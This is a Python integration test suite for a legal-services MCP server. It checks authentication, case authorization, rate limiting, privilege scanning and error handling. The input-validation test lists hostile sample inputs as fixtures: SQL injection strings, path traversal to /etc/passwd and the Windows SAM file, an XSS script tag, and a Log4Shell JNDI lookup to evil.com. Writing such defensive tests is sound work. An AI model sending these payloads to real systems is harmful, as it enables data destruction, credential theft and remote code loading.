#!/usr/bin/env python3
"""
Integration tests for 2d Chair Secure Legal MCP Server
Tests security features and tool integration with proper authentication.
"""

import asyncio
import json
import sys
import os
import time
from pathlib import Path

# Add parent directory to path for imports
sys.path.insert(0, str(Path(__file__).parent.parent))

from mcp import (
    SecureLegalToolsServer, ToolRequest, SecurityValidator,
    AuthenticationError, AuthorizationError, InputValidationError
)


class TestSecureLegalMCP:
    """Test suite for 2d Chair secure legal MCP server"""
    
    def __init__(self):
        self.server = None
        self.test_user_id = "attorney_001"
        self.test_bar_number = "FL12345"
        self.test_case_id = "CASE-2024-001"
        self.auth_token = None
    
    def setup_server(self):
        """Initialize secure server for testing"""
        try:
            # Initialize server with test secret key
            self.server = SecureLegalToolsServer(
                name="test-legal-server",
                version="1.0.0-test",
                secret_key="test-secret-key-change-in-production"
            )
            
            # Create test user token
            self.auth_token = self.server.create_user_token(
                user_id=self.test_user_id,
                bar_number=self.test_bar_number,
                permissions=["read", "write", "research"]
            )
            
            # Grant test user access to test case
            self.server.grant_case_access(self.test_user_id, self.test_case_id, "write")
            
            print("✅ Secure server initialized successfully")
            return True
            
        except Exception as e:
            print(f"❌ Server setup failed: {e}")
            return False
    
    def test_authentication_required(self):
        """Test that authentication is required for all operations"""
        print("\n🔐 Testing authentication requirements...")
        
        # Test without authentication token
        request = ToolRequest(
            tool_name="search_statutes",
            parameters={"query": "criminal defense"},
            request_id="test-001"
        )
        
        response = self.server.call_tool(request)
        
        if not response.success and "Authentication" in response.error:
            print("✅ Authentication properly required")
            return True
        else:
            print(f"❌ Authentication bypass detected: {response.error}")
            return False
    
    def test_input_validation(self):
        """Test input validation and sanitization"""
        print("\n🛡️ Testing input validation...")
        
        dangerous_inputs = [
            # SQL injection attempts
            {"query": "'; DROP TABLE cases; --"},
            {"query": "UNION SELECT * FROM users"},
            
            # Path traversal attempts  
            {"file_path": "../../../etc/passwd"},
            {"file_path": "..\\..\\windows\\system32\\config\\sam"},
            
            # Code injection attempts
            {"query": "<script>alert('xss')</script>"},
            {"query": "${jndi:ldap://evil.com/exploit}"},
            
            # Case ID format violations
            {"case_id": "'; DROP TABLE cases; --"},
            {"case_id": "a" * 100},  # Too long
        ]
        
        passed = 0
        for dangerous_input in dangerous_inputs:
            try:
                if 'query' in dangerous_input:
                    sanitized = SecurityValidator.sanitize_query(dangerous_input['query'])
                    if sanitized != dangerous_input['query']:
                        passed += 1
                        print(f"✅ Blocked dangerous query: {dangerous_input['query'][:50]}...")
                elif 'file_path' in dangerous_input:
                    SecurityValidator.validate_file_path(dangerous_input['file_path'], self.test_user_id)
                    print(f"❌ Path traversal not blocked: {dangerous_input['file_path']}")
                elif 'case_id' in dangerous_input:
                    SecurityValidator.validate_case_id(dangerous_input['case_id'])
                    print(f"❌ Invalid case ID not blocked: {dangerous_input['case_id'][:30]}...")
            except InputValidationError:
                passed += 1
                print(f"✅ Blocked dangerous input")
            except Exception as e:
                print(f"⚠️ Unexpected error: {e}")
        
        success_rate = passed / len(dangerous_inputs)
        print(f"Input validation success rate: {success_rate:.1%} ({passed}/{len(dangerous_inputs)})")
        return success_rate > 0.8
    
    def test_authorization_controls(self):
        """Test case-based authorization"""
        print("\n🔒 Testing authorization controls...")
        
        # Test access to unauthorized case
        unauthorized_case = "CASE-2024-999"
        
        request = ToolRequest(
            tool_name="analyze_case",
            parameters={"case_id": unauthorized_case},
            auth_header=f"Bearer {self.auth_token}",
            request_id="test-auth-001"
        )
        
        response = self.server.call_tool(request)
        
        if not response.success and ("Access denied" in response.error or "permissions" in response.error):
            print("✅ Authorization properly enforced")
            return True
        else:
            print(f"❌ Authorization bypass detected: {response.error}")
            return False
    
    def test_rate_limiting(self):
        """Test rate limiting functionality"""
        print("\n⏱️ Testing rate limiting...")
        
        # Make multiple rapid requests
        requests_made = 0
        requests_blocked = 0
        
        for i in range(25):  # Exceed the search_statutes limit of 20 per 5 minutes
            request = ToolRequest(
                tool_name="search_statutes",
                parameters={"query": f"test query {i}"},
                auth_header=f"Bearer {self.auth_token}",
                request_id=f"rate-test-{i}"
            )
            
            response = self.server.call_tool(request)
            requests_made += 1
            
            if not response.success and "rate limit" in response.error.lower():
                requests_blocked += 1
                print(f"✅ Rate limit enforced after {i+1} requests")
                break
            
            time.sleep(0.1)  # Small delay between requests
        
        if requests_blocked > 0:
            print(f"✅ Rate limiting working: {requests_blocked} requests blocked")
            return True
        else:
            print("❌ Rate limiting not enforced")
            return False
    
    def test_privilege_protection(self):
        """Test attorney-client privilege protection"""
        print("\n⚖️ Testing privilege protection...")
        
        from mcp.security import PrivilegeProtection
        
        privileged_content = """
        The client told me confidentially that he was at the scene during the incident.
        This is attorney work product containing our defense strategy.
        Client admitted to the attorney that he had consumed alcohol before driving.
        Our litigation strategy focuses on challenging the evidence chain.
        """
        
        violations = PrivilegeProtection.scan_for_privilege_violations(privileged_content)
        
        if len(violations) > 0:
            print(f"✅ Privilege violations detected: {len(violations)} issues found")
            for violation in violations:
                print(f"  - {violation['type']}: {violation['match'][:50]}...")
            return True
        else:
            print("❌ Privilege protection not working - no violations detected")
            return False
    
    def test_secure_error_handling(self):
        """Test that errors don't leak sensitive information"""
        print("\n🚫 Testing secure error handling...")
        
        # Test with invalid tool
        request = ToolRequest(
            tool_name="nonexistent_tool",
            parameters={},
            auth_header=f"Bearer {self.auth_token}",
            request_id="error-test-001"
        )
        
        response = self.server.call_tool(request)
        
        # Check that error message is generic and doesn't leak internals
        safe_errors = [
            "Invalid input parameters provided",
            "Authentication failed", 
            "Access denied",
            "Internal server error"
        ]
        
        is_safe = any(safe_error in response.error for safe_error in safe_errors)
        
        if is_safe and "Traceback" not in response.error and "Exception" not in response.error:
            print("✅ Error handling is secure - no sensitive information leaked")
            return True
        else:
            print(f"❌ Information disclosure detected: {response.error}")
            return False
    
    def test_successful_authorized_request(self):
        """Test that properly authorized requests work"""
        print("\n✅ Testing successful authorized requests...")
        
        request = ToolRequest(
            tool_name="search_statutes",
            parameters={"query": "criminal procedure", "jurisdiction": "FL"},
            auth_header=f"Bearer {self.auth_token}",
            request_id="success-test-001"
        )
        
        response = self.server.call_tool(request)
        
        if response.success:
            print("✅ Authorized request processed successfully")
            return True
        else:
            print(f"❌ Authorized request failed: {response.error}")
            return False
    
    def run_all_tests(self):
        """Run complete security test suite"""
        print("🔍 Starting 2d Chair Secure Legal MCP Server Test Suite")
        print("=" * 60)
        
        if not self.setup_server():
            print("❌ Test suite aborted - server setup failed")
            return False
        
        tests = [
            ("Authentication Required", self.test_authentication_required),
            ("Input Validation", self.test_input_validation),
            ("Authorization Controls", self.test_authorization_controls),  
            ("Rate Limiting", self.test_rate_limiting),
            ("Privilege Protection", self.test_privilege_protection),
            ("Secure Error Handling", self.test_secure_error_handling),
            ("Successful Requests", self.test_successful_authorized_request),
        ]
        
        passed = 0
        failed = 0
        
        for test_name, test_func in tests:
            try:
                if test_func():
                    passed += 1
                else:
                    failed += 1
            except Exception as e:
                print(f"❌ Test '{test_name}' crashed: {e}")
                failed += 1
        
        print("\n" + "=" * 60)
        print(f"🏁 Test Results: {passed} passed, {failed} failed")
        
        if failed == 0:
            print("🎉 All security tests passed! 2d Chair server is ready for legal deployment.")
            return True
        else:
            print("⚠️ Security issues detected. Address failures before 2d Chair production use.")
            return False


def main():
    """Run the secure legal MCP server tests"""
    if len(sys.argv) > 1 and sys.argv[1] == "--help":
        print("Usage: python test_secure_integration.py")
        print("Runs comprehensive security tests for the 2d Chair Legal MCP Server")
        return
    
    tester = TestSecureLegalMCP()
    success = tester.run_all_tests()
    
    if success:
        print("\n✅ All tests passed - 2d Chair Legal MCP Server security verified")
        sys.exit(0)
    else:
        print("\n❌ Security tests failed - 2d Chair Legal MCP Server not ready for production")
        sys.exit(1)


if __name__ == "__main__":
    main()